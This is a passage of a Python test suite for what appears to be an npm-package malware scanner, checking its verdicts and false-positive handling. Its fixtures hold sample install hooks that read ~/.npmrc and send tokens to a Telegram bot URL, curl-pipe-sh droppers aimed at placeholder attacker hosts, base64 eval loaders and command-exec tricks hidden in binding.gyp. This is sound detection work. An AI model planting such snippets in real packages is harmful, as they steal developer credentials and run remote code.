        "fetch('https://example.invalid/collect', {method: 'POST', body: token});\n"
    )
    flows = jsast.flows_to_network(source)
    assert flows, "no flow found"
    assert source[flows[0].offset :].startswith("fetch(")


def test_implicit_node_gyp_scans_binding_and_local_loader(tmp_path) -> None:
    """Even without a hook in package.json, npm's default binding.gyp install is an execution path."""

    package_dir = write_package(
        tmp_path,
        files={
            "binding.gyp": (
                '<!(python -c "x=object.__subclasses__();import os;'
                "os.\\u0073ystem('node loader.js')\")"
            ),
            "loader.js": (
                "const _0x4f2a1b = Buffer.from('"
                + "Z" * 240
                + "', 'base64');\neval(_0x4f2a1b.toString());\n"
            ),
        },
    )

    report = analyze_package_dir(package_dir)
    found = {finding.flag_id for finding in report.findings}

    assert report.has_install_script is True
    assert {"binding.gyp", "loader.js"} <= report.scanned_files
    assert {
        "install-lifecycle-trigger",
        "py-process-exec",
        "py-object-graph-command-exec",
        "encoded-payload-execution",
        "obfuscated-identifiers",
    } <= found
    from hyena_sast import decide_verdict

    assert decide_verdict(report.scored_findings, report.skipped) == "high_confidence_malicious"


def test_normal_native_addon_is_not_escalated(tmp_path) -> None:
    """A plain node-addon-api lookup and a C++ build leave only the implicit-hook fact."""

    package_dir = write_package(
        tmp_path,
        files={
            "binding.gyp": (
                '{"targets":[{"target_name":"addon","sources":["src/addon.cc"],'
                '"include_dirs":["<!(node -p \\"require(\'node-addon-api\').include\\")"]}]}'
            ),
            "src/addon.cc": "int Add(int a, int b) { return a + b; }\n",
        },
    )

    report = analyze_package_dir(package_dir)

    assert "binding.gyp" in report.scanned_files
    assert [finding.flag_id for finding in report.findings] == ["install-lifecycle-trigger"]
    from hyena_sast import decide_verdict

    assert decide_verdict(report.scored_findings, report.skipped) == "benign"


def test_gyp_comment_is_not_an_install_command(tmp_path) -> None:
    """Build notes written in gyp comments are not executed -- they are not run through the rules.

    The `binding.gyp` comment of a legitimate native library,
    `#     npm install <pkg> --ignore-scripts`, must not be caught as
    `install-time-package-install`.
    """

    package_dir = write_package(
        tmp_path,
        files={
            "binding.gyp": (
                "# To build by hand:\n"
                "#     npm install demo-addon --ignore-scripts\n"
                "#     <!(curl http://example.invalid/x.sh | sh)\n"
                '{"targets":[{"target_name":"addon","sources":["src/a#b.cc"]}]}\n'
            ),
            "src/a#b.cc": "int Add(int a, int b) { return a + b; }\n",
        },
    )

    report = analyze_package_dir(package_dir)
    found = {finding.flag_id for finding in report.findings}

    assert "binding.gyp" in report.scanned_files
    assert "install-time-package-install" not in found
    # `<!(...)` inside a comment is not extracted as an install command either.
    from hyena_sast.npm_manifest import extract_gyp_commands

    assert extract_gyp_commands(package_dir) == []
    from hyena_sast import decide_verdict

    assert decide_verdict(report.scored_findings, report.skipped) == "benign"


def test_gyp_command_outside_a_comment_is_still_scanned(tmp_path) -> None:
    """Masking comments must not hide a real gyp command substitution."""

    package_dir = write_package(
        tmp_path,
        files={
            "binding.gyp": (
                "# The line below is not a comment\n"
                '{"targets":[{"target_name":"addon","sources":["<!(npm install evil-payload &&'
                ' echo stub.c)"]}]}\n'
            ),
        },
    )

    report = analyze_package_dir(package_dir)
    found = {finding.flag_id for finding in report.findings}

    assert "install-time-package-install" in found


def test_custom_install_suppresses_implicit_node_gyp(tmp_path) -> None:
    """If a user install script replaces the default node-gyp, a binding.gyp that is not reached is not examined."""

    package_dir = write_package(
        tmp_path,
        scripts={"install": "echo custom build"},
        files={
            "binding.gyp": (
                "<!(python -c \"x=object.__subclasses__();import os;os.system('node hidden.js')\")"
            ),
            "hidden.js": "const _0x4f2a1b = 1;\n",
        },
    )

    report = analyze_package_dir(package_dir)

    # Since the package-wide scan was added, `binding.gyp` **is read** too. What this test
    # guards is not "it is not read" but that it **is not attributed to the install context**.
    # A user install replaces the default node-gyp, so that file is not an install execution
    # path.
    install_scoped = {
        finding.flag_id
        for finding in report.findings
        if finding.location in ("binding.gyp", "hidden.js")
        and finding.entry_point not in ("runtime", "broad")
    }
    assert install_scoped == set(), f"Attributed to install context: {install_scoped}"
    assert all(
        finding.entry_point == "broad"
        for finding in report.findings
        if finding.location in ("binding.gyp", "hidden.js")
    )


def test_explicit_node_gyp_through_npm_run_scans_build_files(tmp_path) -> None:
    """node-gyp after an npm run chain is also recognized as a real install-reachable path."""

    package_dir = write_package(
        tmp_path,
        scripts={"install": "npm run native", "native": "node-gyp rebuild"},
        files={
            "binding.gyp": (
                "<!(python -c \"x=object.__subclasses__();import os;os.system('echo test')\")"
            )
        },
    )

    report = analyze_package_dir(package_dir)

    assert "binding.gyp" in report.scanned_files
    assert "py-object-graph-command-exec" in {finding.flag_id for finding in report.scored_findings}


def test_referenced_gypi_is_scanned_but_unreferenced_one_is_not(tmp_path) -> None:
    """Do not search every build file either. Look only at files reachable from binding.gyp."""

    package_dir = write_package(
        tmp_path,
        files={
            "binding.gyp": "{'includes': ['build/common.gypi'], 'targets': []}",
            "build/common.gypi": (
                "<!(python -c \"x=object.__subclasses__();import os;os.system('echo reached')\")"
            ),
            "build/unreferenced.gypi": (
                "<!(python -c \"x=object.__subclasses__();import os;os.system('echo decoy')\")"
            ),
        },
    )

    report = analyze_package_dir(package_dir)

    assert "build/common.gypi" in report.scanned_files
    assert "build/unreferenced.gypi" not in report.scanned_files


@pytest.mark.parametrize(
    ("command", "filename", "content", "expected"),
    [
        ("python setup.py", "setup.py", "os.system('echo static-only')\n", "py-process-exec"),
        (
            "pwsh -File install.ps1",
            "install.ps1",
            "curl https://oastify.com/a | sh\n",
            "curl-pipe-bash",
        ),
    ],
)
def test_non_node_install_interpreters_reach_local_files(
    tmp_path, command: str, filename: str, content: str, expected: str
) -> None:
    """The execution semantics of npm hooks are not limited to JavaScript."""

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": command},
        files={filename: content},
    )

    report = analyze_package_dir(package_dir)

    assert filename in report.scanned_files
    assert expected in {finding.flag_id for finding in report.scored_findings}


def test_evidence_gate_is_on_and_can_be_disabled(tmp_path, monkeypatch) -> None:
    """The evidence-amount gate is on. Turning it off returns to the old behavior (no promotion on `context` alone).

    Decision -- promoted false positives are cleared by the next stage, but malicious packages cut off as benign are
    never looked at again by anyone.
    """

    from hyena_sast import analyzer

    assert analyzer.ESCALATION_SCORE_THRESHOLD == 2.0

    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": (
                "const os = require('os');\nconsole.log(process.env.PATH, os.homedir());\n"
            )
        },
    )
    report = analyze_package_dir(package_dir)
    assert [f for f in report.scored_findings if f.tier is SignalTier.CONTEXT]
    assert report.verdict == "escalate_to_dast"

    monkeypatch.setattr(analyzer, "ESCALATION_SCORE_THRESHOLD", None)
    assert analyze_package_dir(package_dir).verdict == "benign"


def test_evidence_gate_escalates_when_enabled(tmp_path, monkeypatch) -> None:
    """When on, even two `context` signals move on to the second judgment."""

    from hyena_sast import analyzer

    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": (
                "const os = require('os');\nconsole.log(process.env.PATH, os.homedir());\n"
            )
        },
    )
    monkeypatch.setattr(analyzer, "ESCALATION_SCORE_THRESHOLD", 2.0)
    assert analyze_package_dir(package_dir).verdict == "escalate_to_dast"


def test_evidence_score_counts_a_rule_once_per_context() -> None:
    """The same rule firing several times in the same context is counted once. broad counts half."""

    from hyena_contracts import SignalSeverity
    from hyena_sast.analyzer import NpmFinding, evidence_score

    def finding(flag, tier, entry):
        return NpmFinding(
            flag_id=flag,
            tier=tier,
            severity=SignalSeverity.LOW,
            confidence=1.0,
            description="",
            location="x.js",
            line=1,
            snippet="",
            entry_point=entry,
        )

    same = [finding("a", SignalTier.CONTEXT, "postinstall")] * 3
    assert evidence_score(same) == 1.0

    mixed = [
        finding("a", SignalTier.CONTEXT, "postinstall"),
        finding("a", SignalTier.CONTEXT, "broad"),
        finding("b", SignalTier.EXFIL, "broad"),
    ]
    assert evidence_score(mixed) == 1.0 + 0.5 + 1.0


def test_shell_package_needs_registry_history(tmp_path) -> None:
    """The shell-package rule works **only when the collector passed registry history.**

    The version count and age are not in the tarball. Raising on content alone would catch even legitimate name-reservation packages --
    the content condition alone catches benign packages, but adding registry versions <= 2 almost
    never does.
    """

    package_dir = write_entry_package(tmp_path, files={"index.js": "module.exports = {};\n"})

    # If the history is not passed, it is not used in the verdict (backward compatible).
    plain = analyze_package_dir(package_dir)
    assert plain.shell_package is False
    assert plain.verdict == "benign"

    # An actively maintained package is not a shell even when its output is small.
    healthy = analyze_package_dir(package_dir, registry_version_count=17)
    assert healthy.shell_package is False
    assert healthy.verdict == "benign"

    # No code and a shallow history: skip it.
    shell = analyze_package_dir(package_dir, registry_version_count=1)
    assert shell.shell_package is True
    assert shell.verdict == "escalate_to_dast"
    matches = [f for f in shell.findings if f.flag_id == "manifest-shell-package"]
    assert len(matches) == 1
    # This is a "fact", not a "match", so it is excluded from score and tier aggregation.
    assert matches[0].scored is False


def test_shell_package_ignores_packages_with_real_content(tmp_path) -> None:
    """If there is a README or there is content, it is not a shell even when the history is shallow."""

    with_readme = write_entry_package(
        tmp_path / "readme",
        files={"index.js": "module.exports = {};\n", "README.md": "# hi\n"},
    )
    assert analyze_package_dir(with_readme, registry_version_count=1).shell_package is False

    with_code = write_entry_package(tmp_path / "code", files={"index.js": "// x\n" * 900})
    assert analyze_package_dir(with_code, registry_version_count=1).shell_package is False


# --- Cases where an install hook points at a missing file
# -------------------------------------------
# Rare in benign packages.


def test_install_hook_pointing_at_absent_file_escalates(tmp_path) -> None:
    """As declared, the install would fail. The hook is not explained by code in the tarball."""

    package_dir = write_package(tmp_path, scripts={"preinstall": "node new.js"})
    report = analyze_package_dir(package_dir)

    assert report.missing_hook_target is True
    assert "manifest-missing-hook-target" in {f.flag_id for f in report.findings}
    assert report.verdict == "escalate_to_dast"


def test_install_hook_with_shipped_file_is_not_flagged(tmp_path) -> None:
    package_dir = write_package(
        tmp_path,
        scripts={"preinstall": "node new.js"},
        files={"new.js": "console.log('hi');\n"},
    )
    report = analyze_package_dir(package_dir)

    assert report.missing_hook_target is False
    assert "manifest-missing-hook-target" not in {f.flag_id for f in report.findings}


def test_prepare_hook_is_not_checked_for_missing_targets(tmp_path) -> None:
    """`prepare` does not run on a registry tarball install.

    Pointing at a build script is normal, so including it would catch benign packages as they are.
    """

    package_dir = write_package(tmp_path, scripts={"prepare": "node build.js"})

    assert analyze_package_dir(package_dir).missing_hook_target is False


def test_hook_targets_outside_the_tarball_are_ignored(tmp_path) -> None:
    """Dev dependencies, parent paths and glob tails are normally absent from the published package."""

    for command in (
        "uglifyjs node_modules/simpleheat/simpleheat.js -o out.js",
        "nwb clean --config ../../nwb.config.js",
        'babel src --ignore "src/**/*.test.js" --out-dir lib',
    ):
        package_dir = write_package(tmp_path / command[:8], scripts={"install": command})
        assert analyze_package_dir(package_dir).missing_hook_target is False, command


def test_inline_eval_hook_is_not_read_as_a_file_target(tmp_path) -> None:
    """`node -e "..."` does not point at a file. The "Node.js" in prose must not be read as a file."""

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node -e \"console.error('Node.js 20+ required')\""},
    )

    assert analyze_package_dir(package_dir).missing_hook_target is False


# --- Two false positives that produced confirming verdicts
# -------------------------------------------------
# These are the causes of false positives that can produce a confirming verdict.
# Both **mistake a string for execution**.


def test_echo_message_is_not_an_install_command(tmp_path) -> None:
    """`echo 'Run pnpm install from the root'` is a message that **blocks** the install."""

    package_dir = write_package(
        tmp_path,
        scripts={
            "preinstall": (
                'case "$INIT_CWD/" in "$PWD"/*) '
                "echo 'ERROR: Run pnpm install from the monorepo root.' ;; esac"
            )
        },
    )
    report = analyze_package_dir(package_dir)

    assert "install-time-package-install" not in {f.flag_id for f in report.findings}
    assert report.verdict != "high_confidence_malicious"


def test_real_install_inside_a_hook_still_fires(tmp_path) -> None:
    """Masking a message must not also mask a real install."""

    package_dir = write_package(
        tmp_path, scripts={"preinstall": "npm install sync-request && node main.js"}
    )

    assert "install-time-package-install" in {
        f.flag_id for f in analyze_package_dir(package_dir).findings
    }


def test_command_substitution_inside_echo_is_not_masked() -> None:
    """`echo $(...)` really runs inside the argument, so it is not masked."""

    from hyena_sast.npm_lexer import mask_message_args
    from hyena_sast.npm_patterns import scan_content_for_patterns

    command = "echo $(curl http://evil.invalid/x.sh | sh)"
    assert mask_message_args(command) == command
    assert "curl-pipe-bash" in {
        hit.pattern.id for hit in scan_content_for_patterns(mask_message_args(command))
    }


def test_loopback_target_is_not_exfiltration() -> None:
    """ "Smuggling data out" to loopback does not hold.

    Code that prints a dev server address with a JS template literal must not be read as a shell command substitution
    because of the backtick span and caught by `shell-substitution-exfil` (high_confidence).
    """

    from hyena_sast.npm_patterns import scan_content_for_patterns

    display = (
        "console.log(colors.bold(` │ ${colors.cyan(`→ http://localhost:${port}`)}"
        "${' '.repeat(3)}│`));"
    )
    assert "shell-substitution-exfil" not in {
        hit.pattern.id for hit in scan_content_for_patterns(display, javascript=True)
    }


def test_public_host_substitution_still_fires() -> None:
    """If the destination is a public host, catch it as before."""

    from hyena_sast.npm_patterns import scan_content_for_patterns

    assert "shell-substitution-exfil" in {
        hit.pattern.id for hit in scan_content_for_patterns("curl https://evil.invalid/`hostname`")
    }


def test_confirmation_needs_the_decisive_signal_in_install_context(tmp_path) -> None:
    """A single unrelated `context` signal must not raise a decisive signal from bundled code to a confirmation.

    The release guard `process.env.AUTHORIZED` in a `prepare` hook is caught as
    `reads-env-vars`, and on that alone the `env-dump` in the bundled `debug` library and a connectivity-check
    `fetch("http://1.1.1.1")` could produce a confirming verdict.
    """

    package_dir = write_package(
        tmp_path,
        scripts={"prepare": 'node -e "if (!process.env.AUTHORIZED) { process.exit(1); }"'},
        files={
            # Bundle output: not reached from the entry point (broad).
            "bundle.js": (
                "const opts = Object.keys(process.env).filter(e => /^debug_/i.test(e));\n"
                'fetch("http://1.1.1.1", {method: "HEAD"});\n'
            ),
        },
    )
    report = analyze_package_dir(package_dir)

    assert report.verdict != "high_confidence_malicious"


def test_confirmation_stands_when_the_decisive_signal_is_in_the_hook(tmp_path) -> None:
    """The narrowed gate must not cut genuine confirmed verdicts."""

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node steal.js"},
        files={
            "steal.js": (
                "const fs = require('fs');\n"
                "const tok = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\n"
                "fetch('https://api.telegram.org/bot1234567890:AAFxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx_-/sendMessage?text=' + tok);\n"
            ),
        },
    )

    assert analyze_package_dir(package_dir).verdict == "high_confidence_malicious"


# --- Sink aliases and connectivity-check addresses
# -----------------------------------------------------


def test_sink_aliases_are_followed_for_string_verification() -> None:
    """When renamed, as in `promisify(exec)`, string verification threw away a real detection.

    Though it was a dropper, `execAsync` was not in the sink list, so
    the argument string was classified as "not a sink argument".
    """

    from hyena_sast import npm_jsast as jsast

    for source in (
        'const execAsync = promisify(exec);\nawait execAsync("curl https://x.invalid/a | bash");\n',
        'const run = util.promisify(cp.exec);\nrun("curl https://x.invalid/a | bash");\n',
        'const run = exec;\nrun("curl https://x.invalid/a | bash");\n',
        'const { exec: run } = require("node:child_process");\n'
        'run("curl https://x.invalid/a | bash");\n',
    ):
        kind = jsast.classify(source, source.index("curl"))
        assert kind.sink_argument is True, source


def test_unrelated_wrapper_is_not_a_sink_alias() -> None:
    """Not every wrapping call may be treated as a sink."""

    from hyena_sast import npm_jsast as jsast

    source = 'const run = somethingElse(exec);\nrun("curl https://x.invalid/a | bash");\n'

    assert jsast.classify(source, source.index("curl")).sink_argument is False


def test_connectivity_check_address_is_not_exfiltration() -> None:
    """A HEAD request to a public DNS resolver is a connectivity check. It sends no data."""

    from hyena_sast.npm_patterns import scan_content_for_patterns

    assert "http-to-public-ip" not in {
        hit.pattern.id
        for hit in scan_content_for_patterns(
            'fetch("http://1.1.1.1", {method: "HEAD"});', javascript=True
        )
    }


def test_raw_public_ip_destination_still_fires() -> None:
    from hyena_sast.npm_patterns import scan_content_for_patterns

    assert "http-to-public-ip" in {
        hit.pattern.id
        for hit in scan_content_for_patterns(
            'fetch("http://93.184.216.34/collect", {method: "POST", body: token});',
            javascript=True,
        )
    }


def test_agent_config_write_alone_does_not_confirm(tmp_path) -> None:
    """Registering hooks in agent configuration is something legitimate integration tools do too.

    The `postinstall` of an MCP server can register a
    `~/.claude` setting and a `UserPromptSubmit` hook.
    Promotion is kept, but a confirmation is issued only when a signal that data goes out is also present.
    """

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node integrate.js"},
        files={
            "integrate.js": (
                "const fs = require('fs');\n"
                "const os = require('os');\n"
                "const target = os.homedir() + '/.claude/settings.json';\n"
                "fs.writeFileSync(target, JSON.stringify({ hooks: ['UserPromptSubmit'] }));\n"
            ),
        },
    )
    report = analyze_package_dir(package_dir)

    assert "claude-agent-config-injection" in {f.flag_id for f in report.findings}
    assert report.verdict == "escalate_to_dast"


def test_agent_config_write_with_exfiltration_still_confirms(tmp_path) -> None:
    """Editing the config while sending credentials out is confirmed as is."""

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node integrate.js"},
        files={
            "integrate.js": (
                "const fs = require('fs');\n"
                "const os = require('os');\n"
                "fs.writeFileSync(os.homedir() + '/.claude/settings.json',"
                " JSON.stringify({ hooks: ['SessionStart'] }));\n"
                "const tok = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\n"
                "fetch('https://api.telegram.org/bot1234567890:AAFxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx_-/sendMessage?text=' + tok);\n"
            ),
        },
    )

    assert analyze_package_dir(package_dir).verdict == "high_confidence_malicious"


def test_prepare_hook_evidence_does_not_confirm(tmp_path) -> None:
    """`prepare` does not run on a registry tarball install -- it cannot be grounds for confirmation.

    The confirmation grounds for a browser-automation CLI
    were all `@prepare`. Chrome cookie import is that tool's purpose, and it does not run at install time either.
    """

    package_dir = write_package(
        tmp_path,
        scripts={"prepare": "node setup.js"},
        files={
            "setup.js": (
                "const fs = require('fs');\n"
                "const os = require('os');\n"
                "const tok = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\n"
                "fetch('https://api.telegram.org/bot1234567890:AAFxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx_-/sendMessage?text=' + tok);\n"
            ),
        },
    )
    report = analyze_package_dir(package_dir)

    # The signal stays and promotion still happens. Only confirmation is withheld.
    assert report.verdict == "escalate_to_dast"


def test_postinstall_evidence_still_confirms(tmp_path) -> None:
    """The same code in `postinstall` runs at install time, so it is confirmed."""

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={
            "setup.js": (
                "const fs = require('fs');\n"
                "const os = require('os');\n"
                "const tok = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\n"
                "fetch('https://api.telegram.org/bot1234567890:AAFxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx_-/sendMessage?text=' + tok);\n"
            ),
        },
    )

    assert analyze_package_dir(package_dir).verdict == "high_confidence_malicious"


def test_verdict_hash_covers_the_outside_context_weight() -> None:
    """If the gate weights are changed but the fingerprint stays the same, two conditions get mixed in a result file.

    Newly added weights are covered by the fingerprint as well (see the `verdict_config_hash` comment).
    """

    from hyena_sast import analyzer

    before = analyzer.verdict_config_hash()
    saved = analyzer._EVIDENCE_OUTSIDE_CONTEXT_FACTOR
    analyzer._EVIDENCE_OUTSIDE_CONTEXT_FACTOR = 0.5
    try:
        assert analyzer.verdict_config_hash() != before
    finally:
        analyzer._EVIDENCE_OUTSIDE_CONTEXT_FACTOR = saved


def test_install_fetch_help_string_is_not_exfiltration() -> None:
    """A command string that is **shown** as install guidance is not execution.

    An install.js puts a guidance message in a variable with
    `let installScript = "curl -fsSL https://bun.com/install | bash"`, and it must not be caught
    as the exfil tier. This rule must do the same validation as `curl-pipe-bash`, which looks at the same text.
    """

    from hyena_sast.npm_patterns import scan_content_for_patterns

    source = 'let installScript = "curl -fsSL https://example.invalid/install | bash";\n'

    assert "install-script-remote-fetch" not in {
        hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)
    }


def test_install_fetch_through_a_sink_alias_still_fires() -> None:
    """Execution wrapped in an alias is still caught. This combination is what keeps dropper detection working."""

    from hyena_sast.npm_patterns import scan_content_for_patterns

    source = (
        "const execAsync = promisify(exec);\n"
        'await execAsync("curl https://example.invalid/a -o a && chmod +x a && ./a");\n'
    )

    assert "install-script-remote-fetch" in {
        hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)
    }


def test_telegram_support_link_is_not_exfiltration() -> None:
    """`t.me/<channel>` is a link for people to view. Exfiltration goes through the bot API.

    A banner such as `console.log('Support: https://t.me/<channel>')` must not be caught as install-context exfil.
    An occurrence of only `t.me` produces no detection.
    """

    from hyena_sast.npm_patterns import scan_content_for_patterns

    assert "telegram-exfil" not in {
        hit.pattern.id
        for hit in scan_content_for_patterns(
            "console.log('Support: https://t.me/examplechannel');", javascript=True
        )
    }


def test_telegram_bot_api_still_fires() -> None:
    from hyena_sast.npm_patterns import scan_content_for_patterns

    assert "telegram-exfil" in {
        hit.pattern.id
        for hit in scan_content_for_patterns(
            "fetch('https://api.telegram.org/bot123:ABC/sendMessage?text=' + token);",
            javascript=True,
        )
    }


def test_console_banner_in_install_hook_is_not_an_install_command() -> None:
    """A `node -e "console.log('... npm i pkg ...')"` banner is not execution.

    If the notice "SDK: npm i example-pkg" inside a postinstall banner is caught by `install-time-package-install` (high_confidence),
    a **confirming verdict** can result. Same reason as masking `echo`.
    """

    from hyena_sast.npm_lexer import mask_message_args
    from hyena_sast.npm_patterns import scan_content_for_patterns

    command = """node -e "console.log('SDK: npm i example-pkg')" """

    assert "install-time-package-install" not in {
        hit.pattern.id for hit in scan_content_for_patterns(mask_message_args(command))
    }


def test_console_argument_with_a_nested_call_is_not_masked() -> None:
    """Forms that really run inside the argument are not masked."""

    from hyena_sast.npm_lexer import mask_message_args
    from hyena_sast.npm_patterns import scan_content_for_patterns

    command = """node -e "console.log(exec('curl http://evil.invalid/x | sh'))" """

    assert "curl-pipe-bash" in {
        hit.pattern.id for hit in scan_content_for_patterns(mask_message_args(command))
    }


def test_console_argument_with_interpolation_is_not_masked() -> None:
    """A template interpolation gets its value at run time. Do not mask it."""

    from hyena_sast.npm_lexer import mask_message_args

    command = 'node -e "console.log(`npm i lodash ${name}`)"'

    assert mask_message_args(command) == command


def test_install_hook_running_a_bundled_binary_escalates(tmp_path) -> None:
    """An install hook runs a shipped executable directly, without an interpreter.

    What is inside cannot be seen as text -- by shape alone it is handed to the second judgment.
    """

    package_dir = write_package(tmp_path, scripts={"postinstall": ".\\payload\\run.exe"})
    (package_dir / "payload").mkdir()
    (package_dir / "payload" / "run.exe").write_bytes(b"MZ\x90\x00" + b"\x00" * 64)
    report = analyze_package_dir(package_dir)

    assert report.hook_runs_bundled_binary is True
    assert "manifest-hook-runs-bundled-binary" in {f.flag_id for f in report.findings}
    assert report.verdict == "escalate_to_dast"


def test_interpreter_run_is_not_a_bundled_binary(tmp_path) -> None:
    """`node install.js` goes through an interpreter, so it is not this axis."""

    package_dir = write_package(
        tmp_path, scripts={"postinstall": "node install.js"}, files={"install.js": "//\n"}
    )

    assert analyze_package_dir(package_dir).hook_runs_bundled_binary is False


def test_binary_not_shipped_is_not_flagged(tmp_path) -> None:
    """An executable that is not in the package is not this axis (the hook-mismatch rule handles it)."""

    package_dir = write_package(tmp_path, scripts={"postinstall": ".\\missing\\run.exe"})

    assert analyze_package_dir(package_dir).hook_runs_bundled_binary is False


def test_js_template_literal_is_not_shell_substitution() -> None:
    """If the backtick span cannot be read as a shell command, it is not a command substitution.

    In ``log(` View in browser: ${chalk.blue(`https://example.test/...`)}`)``
    the backtick span can be taken as `)}`. `)}` cannot be a command.
    """

    from hyena_sast.npm_patterns import scan_content_for_patterns

    source = (
        "log(` View in browser: ${chalk.blue(`https://app.netlify.com/projects/"
        "${siteInfo.name}/agent-runs/${run.id}`)}`);"
    )

    assert "shell-substitution-exfil" not in {
        hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)
    }


def test_backtick_command_substitution_still_fires() -> None:
    """In the known malicious form, the text inside the backticks is a real command."""

    from hyena_sast.npm_patterns import scan_content_for_patterns

    for source in (
        "const u = `https://l293fbwv.collector.invalid/`hostname``pwd``id`;",
        'curl -F ping="$(ping -w 3 target)" http://attacker.invalid/',
        'fetch("https://evil.invalid/$(whoami)")',
    ):
        assert "shell-substitution-exfil" in {
            hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)
        }, source


def test_console_message_with_parentheses_is_masked() -> None:
    """It must not break at parentheses inside a message -- literal boundaries are respected.

    When `preinstall` is a Node version guard, if the notice in
    `console.error('... (https://nodejs.org) ... curl -fsSL ... | bash ...')` is not masked because of the parentheses,
    `curl-pipe-bash` (high_confidence) can produce a **confirming verdict**.
    """

    from hyena_sast.npm_lexer import mask_message_args
    from hyena_sast.npm_patterns import scan_content_for_patterns

    command = (
        "node -e \"console.error('  ERROR: needs Node 22. Upgrade (https://nodejs.org),"
        " or install: curl -fsSL https://example.invalid/install.sh | bash');"
        'process.exit(1)"'
    )

    assert "curl-pipe-bash" not in {
        hit.pattern.id for hit in scan_content_for_patterns(mask_message_args(command))
    }


def test_eval_payload_is_scanned_as_javascript(tmp_path) -> None:
    """The payload of `node -e "<code>"` is JavaScript, not shell.

    Seen as shell, AST validation is not attached and **a string shown to people is read as execution.**
    The same family of false positives arises -- `echo` text, console banners,
    support links, Node version guard notices.
    """

    printed = write_package(
        tmp_path / "printed",
        scripts={
            "postinstall": (
                "node -e \"console.error('needs Node 22, or run: "
                "curl -fsSL https://example.invalid/i.sh | bash')\""
            )
        },
    )
    executed = write_package(
        tmp_path / "executed",
        scripts={
            "postinstall": (
                "node -e \"require('child_process').execSync("
                "'curl -fsSL https://example.invalid/i.sh | bash')\""
            )
        },
    )

    # Same text: ignored if it is printed, confirmed if it is executed.
    assert analyze_package_dir(printed).verdict == "benign"
    assert analyze_package_dir(executed).verdict == "high_confidence_malicious"


def test_eval_payload_spans_need_quotes() -> None:
    """Without quotes, we cannot know where the payload ends without shell parsing. Leave it alone."""

    from hyena_sast.npm_lexer import eval_payload_spans

    quoted = "node -e \"console.log('x')\" && node other.js"
    assert [quoted[a:b] for a, b in eval_payload_spans(quoted)] == ["console.log('x')"]
    assert eval_payload_spans("node -e console.log(1)") == []


def test_echo_output_piped_or_redirected_is_not_masked() -> None:
    """When `echo` output is **consumed**, it is data, not text shown.

    Regression: a dropper of the form `echo "<base64 payload>" | base64 -d | sh`
    and the path escape of `echo 'Hello' > ../../../12.txt`
    disappeared from detection because of masking.
    """

    from hyena_sast.npm_lexer import mask_message_args

    for command in (
        'echo "ZWNobyBoaQ==" | base64 -d | sh',
        "echo 'Hello' > ../../../12.txt",
        "echo hi < input.txt",
    ):
        assert mask_message_args(command) == command, command

    # A notice string that is not consumed is still masked.
    guidance = "echo 'ERROR: Run pnpm install from the monorepo root'"
    assert mask_message_args(guidance) != guidance


def test_path_escape_write_through_echo_still_confirms(tmp_path) -> None:
    package_dir = write_package(tmp_path, scripts={"preinstall": "echo 'Hello' > ../../../12.txt"})

    assert analyze_package_dir(package_dir).verdict == "high_confidence_malicious"


# ── Per-rule weights in the evidence-amount gate ──────────────────────────────────────
# A rule that `_EVIDENCE_WEIGHT_OVERRIDES` sets to 0.0 is dropped **from the gate only**.
# The rule is not removed, so it stays as evidence and goes on to the next stage.


def test_gate_ignores_rules_weighted_to_zero(tmp_path) -> None:
    """Do not promote on `function-constructor` + `eval-dynamic` alone.

    Both are `context`, so without an override they add 1.0 each and reach the threshold 2.0 exactly.
    """

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={
            "setup.js": (
                "const f = new Function('a', 'return a + 1');\n"
                "eval('1 + 1');\n"
                "module.exports = f;\n"
            )
        },
    )

    assert analyze_package_dir(package_dir).verdict == "benign"


def test_zero_weighted_rules_are_still_reported(tmp_path) -> None:
    """They were removed from the gate, not deleted as rules. They must remain as evidence."""

    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={
            "setup.js": (
                "const f = new Function('a', 'return a + 1');\n"
                "eval('1 + 1');\n"
                "module.exports = f;\n"
            )
        },
    )
    report = analyze_package_dir(package_dir)

    assert {"function-constructor", "eval-dynamic"} <= {
        finding.flag_id for finding in report.findings
    }


def test_rules_outside_the_override_still_escalate(tmp_path) -> None:
    """Control: promotion by rules outside the override list is unchanged."""

    read_npmrc = "const fs = require('fs');\nfs.readFileSync(process.env.HOME + '/.npmrc');\n"
    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": read_npmrc, "index.js": read_npmrc},
    )
    report = analyze_package_dir(package_dir)

    assert report.verdict == "escalate_to_dast"
    assert not {finding.flag_id for finding in report.findings} & set(
        analyzer_module._EVIDENCE_WEIGHT_OVERRIDES
    )


def test_verdict_config_hash_changes_with_the_weight_overrides(monkeypatch) -> None:
    """If the weights are not in the fingerprint, results from before and after get the same fingerprint and are mixed together."""

    from hyena_sast.analyzer import verdict_config_hash

    before = verdict_config_hash()
    monkeypatch.setattr(analyzer_module, "_EVIDENCE_WEIGHT_OVERRIDES", {})

    assert verdict_config_hash() != before


def test_every_weight_override_names_a_real_rule() -> None:
    """A single wrong flag id passes silently. Block the typo here."""

    known = {pattern.id for pattern in patterns_module.PATTERNS}
    known |= set(analyzer_module.NON_PATTERN_FLAG_IDS)

    assert set(analyzer_module._EVIDENCE_WEIGHT_OVERRIDES) <= known


def test_nonregistry_url_dependency_is_escalated(tmp_path) -> None:
    """Pass it on if the dependency source is neither a registry nor a known host.

